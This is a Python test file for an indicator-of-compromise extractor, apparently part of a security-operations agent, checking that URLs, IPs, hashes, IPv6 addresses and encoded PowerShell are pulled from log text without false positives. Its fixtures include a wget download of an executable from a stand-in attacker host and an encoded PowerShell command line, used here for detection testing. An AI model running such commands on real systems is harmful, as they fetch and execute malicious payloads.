"""IOC extraction sanity checks."""

from soc_agent.enrichment.extractor import extract_iocs_from_text
from soc_agent.models.iocs import IOCType


def test_extract_ips_urls_hashes_and_strip_domains_from_urls():
    blob = """
    wget http://evil.test/malware.exe from 198.51.100.33
    sha256 abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789
    """
    iocs = extract_iocs_from_text(blob)
    types = {(i.type, i.value) for i in iocs}
    assert (IOCType.url, "http://evil.test/malware.exe") in types
    assert (IOCType.ipv4, "198.51.100.33") in types
    hashes = [i.value for i in iocs if i.type == IOCType.hash_sha256]
    assert hashes and len(hashes[0]) == 64


def test_ipv6_regex_false_positives_not_emitted():
    blob = (
        'ts 2026-05-08T07:11:19Z bad 2026:14:11:21 noise '
        "Sysmon time 14:11:21 host=foo"
    )
    iocs = extract_iocs_from_text(blob)
    assert not any(i.type in (IOCType.ipv4, IOCType.ipv6) for i in iocs)


def test_real_ipv6_normalized():
    blob = "egress 2001:db8::1 allowed"
    iocs = extract_iocs_from_text(blob)
    assert any(i.type == IOCType.ipv6 and i.value == "2001:db8::1" for i in iocs)


def test_path_like_domains_not_extracted():
    blob = "GET /wp-content/warning.html HTTP/1.1 host example.com"
    iocs = extract_iocs_from_text(blob)
    doms = {i.value.lower() for i in iocs if i.type == IOCType.domain}
    assert "warning.html" not in doms
    assert "example.com" in doms


def test_log_filenames_not_domains():
    iocs = extract_iocs_from_text("sshd: user x from /var/log/auth.log")
    doms = {i.value.lower() for i in iocs if i.type == IOCType.domain}
    assert "auth.log" not in doms


def test_powershell_snippet_detection():
    blob = (
        'powershell.exe -NoProfile -EncodedCommand JABzAD0ATgBlAHcALQBPAAGoAZQBDAHQAPQA='
        " nonsense"
    )
    iocs = extract_iocs_from_text(blob)
    assert any(i.type == IOCType.powershell for i in iocs)


def test_executable_like_tokens_not_domains():
    blob = "deleted file officec2rclient.exe.db on host workstation"
    iocs = extract_iocs_from_text(blob)
    assert not any(
        i.type == IOCType.domain and "exe" in i.value.lower()
        for i in iocs
    )
